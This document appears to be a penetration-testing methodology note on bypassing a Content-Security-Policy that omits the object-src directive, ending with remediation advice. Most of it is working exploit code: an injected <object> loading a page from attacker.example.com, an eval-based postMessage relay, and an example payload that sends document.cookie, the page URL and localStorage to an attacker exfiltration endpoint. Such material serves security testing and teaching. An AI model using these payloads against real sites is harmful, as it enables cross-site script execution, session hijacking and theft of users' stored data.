# CSP Bypass via Missing or Permissive `object-src` Directive

## Overview

CSP restricts `script-src` but omits `object-src` → `<object>`/`<embed>` load from any origin. Attacker w/ any XSS foothold uses `<object>`/`<embed>` to load externally-hosted HTML, communicates back via `postMessage` to exec arbitrary JS in target origin. Removes payload size constraints.

## Indicators of Vulnerability

- CSP w/ restrictive `script-src` but `object-src` absent
- `object-src *` or `object-src https:`
- `default-src` not `'none'` and `object-src` missing
- Any XSS exists, even payload-size-limited

## Exploitation Methodology

1. **Confirm `object-src` gap.**

   ```bash
   curl -s -I https://target.example.com/ | grep -i content-security-policy
   # Vulnerable: no object-src, or object-src *
   # Safe:       object-src 'none'
   ```

2. **Inject `<object>` + register `message` listener.**

   ```javascript
   document.body.innerHTML +=
     '<object data="https://attacker.example.com/payload.html" />';
   onmessage = (e) => { eval(JSON.parse(e.data)); };
   ```

3. **Host `payload.html`** on attacker server:

   ```html
   <script>
     top.postMessage(
       JSON.stringify("/* full attack payload — no size limit */"),
       "*"
     );
   </script>
   ```

4. **Deliver full payload** via `postMessage`. `eval()` in target window executes in target origin.

5. **If encoding constraints**, base64-encode setup:

   ```javascript
   javascript:"https://trusted-origin.com";eval(atob("<BASE64_OF_PAYLOAD>"))
   ```

## Example

```http
HTTP/1.1 200 OK
Content-Security-Policy: default-src 'self'; script-src 'self' cdn.target.example.com;
                         img-src *; connect-src 'self' api.target.example.com
                         # No object-src directive
```

```javascript
// Initial XSS payload
var payload = `
  document.body.innerHTML +=
    '<object data="https://attacker.example.com/payload.html" width="1" height="1" />';
  window.onmessage = (e) => { eval(JSON.parse(e.data)); };
`;
```

```html
<!-- attacker.example.com/payload.html -->
<script>
  var attackPayload = `
    fetch('https://attacker.example.com/exfil', {
        method: 'POST',
        mode: 'no-cors',
        body: JSON.stringify({ cookie: document.cookie, url: location.href, storage: JSON.stringify(localStorage) })
    });
  `;
  top.postMessage(JSON.stringify(attackPayload), "*");
</script>
```

## Validation

```bash
curl -s -I "https://target.example.com/" | grep -i content-security-policy \
  | python3 -c "
import sys
csp = sys.stdin.read()
directives = [d.strip() for d in csp.split(';')]
has_object_src = any('object-src' in d for d in directives)
print('object-src present:', has_object_src)
"
# Or: paste CSP into https://csp-evaluator.withgoogle.com/
```

**POC:**
```javascript
// payload.html sends: JSON.stringify("document.title = 'PWNED_' + document.title")
// Title changes confirm execution context
```

## Key Takeaways

- `object-src` separate from `script-src`; devs tightening `script-src` overlook `object-src`.
- `postMessage` relay: `<object>` loads attacker content in separate origin, relays arbitrary-size payload to target window's `onmessage`.
- Severity: P2 combined w/ existing XSS; standalone (no XSS) = informational.

**Remediation:** `Content-Security-Policy: object-src 'none'; ...`
